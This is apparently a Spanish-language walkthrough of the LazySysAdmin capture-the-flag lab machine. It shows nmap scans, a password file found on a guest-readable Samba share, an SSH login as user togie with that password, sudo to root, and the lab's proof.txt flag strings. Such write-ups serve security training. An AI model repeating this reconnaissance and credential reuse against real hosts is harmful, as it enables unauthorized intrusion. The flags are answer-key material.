Dispone de los siguientes servicios escuchando:

	root@kali:/tmp# nmap -p- 172.31.255.123
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-17 23:17 CET
	Nmap scan report for 172.31.255.123
	Host is up (0.00087s latency).
	Not shown: 65529 closed ports
	PORT     STATE SERVICE
	22/tcp   open  ssh
	80/tcp   open  http
	139/tcp  open  netbios-ssn
	445/tcp  open  microsoft-ds
	3306/tcp open  mysql
	6667/tcp open  irc
	MAC Address: 08:00:27:BE:6E:AB (Oracle VirtualBox virtual NIC)

	root@kali:/tmp# nmap -A 172.31.255.123
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-17 23:17 CET
	Nmap scan report for 172.31.255.123
	Host is up (0.00049s latency).
	Not shown: 994 closed ports
	PORT     STATE SERVICE     VERSION
	22/tcp   open  ssh         OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.8 (Ubuntu Linux; protocol 2.0)
	| ssh-hostkey: 
	|   1024 b5:38:66:0f:a1:ee:cd:41:69:3b:82:cf:ad:a1:f7:13 (DSA)
	|   2048 58:5a:63:69:d0:da:dd:51:cc:c1:6e:00:fd:7e:61:d0 (RSA)
	|   256 61:30:f3:55:1a:0d:de:c8:6a:59:5b:c9:9c:b4:92:04 (ECDSA)
	|_  256 1f:65:c0:dd:15:e6:e4:21:f2:c1:9b:a3:b6:55:a0:45 (ED25519)
	80/tcp   open  http        Apache httpd 2.4.7 ((Ubuntu))
	|_http-generator: Silex v2.2.7
	| http-robots.txt: 4 disallowed entries 
	|_/old/ /test/ /TR2/ /Backnode_files/
	|_http-server-header: Apache/2.4.7 (Ubuntu)
	|_http-title: Backnode
	139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
	445/tcp  open  netbios-ssn Samba smbd 4.3.11-Ubuntu (workgroup: WORKGROUP)
	3306/tcp open  mysql       MySQL (unauthorized)
	6667/tcp open  irc         InspIRCd
	| irc-info: 
	|   server: Admin.local
	|   users: 1
	|   servers: 1
	|   chans: 0
	|   lusers: 1
	|   lservers: 0
	|   source ident: nmap
	|   source host: 172.31.255.141
	|_  error: Closing link: (nmap@172.31.255.141) [Client exited]
	MAC Address: 08:00:27:BE:6E:AB (Oracle VirtualBox virtual NIC)
	Device type: general purpose
	Running: Linux 3.X|4.X
	OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
	OS details: Linux 3.2 - 4.9
	Network Distance: 1 hop
	Service Info: Hosts: LAZYSYSADMIN, Admin.local; OS: Linux; CPE: cpe:/o:linux:linux_kernel

	Host script results:
	|_clock-skew: mean: -3h20m00s, deviation: 5h46m24s, median: 0s
	|_nbstat: NetBIOS name: LAZYSYSADMIN, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
	| smb-os-discovery: 
	|   OS: Windows 6.1 (Samba 4.3.11-Ubuntu)
	|   Computer name: lazysysadmin
	|   NetBIOS computer name: LAZYSYSADMIN\x00
	|   Domain name: \x00
	|   FQDN: lazysysadmin
	|_  System time: 2018-11-18T08:17:24+10:00
	| smb-security-mode: 
	|   account_used: guest
	|   authentication_level: user
	|   challenge_response: supported
	|_  message_signing: disabled (dangerous, but default)
	| smb2-security-mode: 
	|   2.02: 
	|_    Message signing enabled but not required
	| smb2-time: 
	|   date: 2018-11-17 23:17:24
	|_  start_date: N/A

	TRACEROUTE
	HOP RTT     ADDRESS
	1   0.49 ms 172.31.255.123

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 23.71 seconds

Dentro del directorio samba compartido, con un usuario guest habilitado, encontramos varios ficheros interesantes. Parece que es el directorio web de apache:

	smb://172.31.255.123/share$/
	deets.txt
	CBF Remembering all these passwords.

	Remember to remove this file and update your password after we push out the server.

	Password 12345

En el mismo directorio anterior, aparece una carpeta wordpress. Si intentamos navegar vía web a ella es accesible y nos aparece un blog:

	172.31.255.123/wordpress/

	Hello world!

	Please dont make me setup wp again 🙁

	My name is togie.

	My name is togie.


Probamos de acceder via ssh con las credenciales 12345 encontrado en el fichero deets.txt y con el usuario togie:


	root@kali:/tmp# ssh togie@172.31.255.123
	##################################################################################################
	#                                          Welcome to Web_TR1                                    #
	#                             All connections are monitored and recorded                         # 
	#                    Disconnect IMMEDIATELY if you are not an authorized user!                   # 
	##################################################################################################

	togie@172.31.255.123's password: 
	Welcome to Ubuntu 14.04.5 LTS (GNU/Linux 4.4.0-31-generic i686)

	 * Documentation:  https://help.ubuntu.com/

	 System information disabled due to load higher than 1.0

	133 packages can be updated.
	0 updates are security updates.

	New release '16.04.5 LTS' available.
	Run 'do-release-upgrade' to upgrade to it.

El usuario togie se encuentra dentro del grupo sudo:

	togie@LazySysAdmin:~$ sudo -l
	[sudo] password for togie: 
	Matching Defaults entries for togie on LazySysAdmin:
	    env_reset, mail_badpass,
	    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

	User togie may run the following commands on LazySysAdmin:
	    (ALL : ALL) ALL

	togie@LazySysAdmin:~$ sudo su
	root@LazySysAdmin:/home/togie# 

Ahora ya podemos leer el fichero proof.txt en el directorio root:

	root@LazySysAdmin:/home/togie# cd /root
	root@LazySysAdmin:~# ls
	proof.txt
	root@LazySysAdmin:~# cat proof.txt 
	WX6k7NJtA8gfk*w5J3&T@*Ga6!0o5UP89hMVEQ#PT9851
	Well done :)
	Hope you learn't a few things along the way.
	Regards,
	Togie Mcdogie




	Enjoy some random strings

	WX6k7NJtA8gfk*w5J3&T@*Ga6!0o5UP89hMVEQ#PT9851
	2d2v#X6x9%D6!DDf4xC1ds6YdOEjug3otDmc1$#slTET7
	pf%&1nRpaj^68ZeV2St9GkdoDkj48Fl$MI97Zt2nebt02
	bhO!5Je65B6Z0bhZhQ3W64wL65wonnQ$@yw%Zhy0U19pu
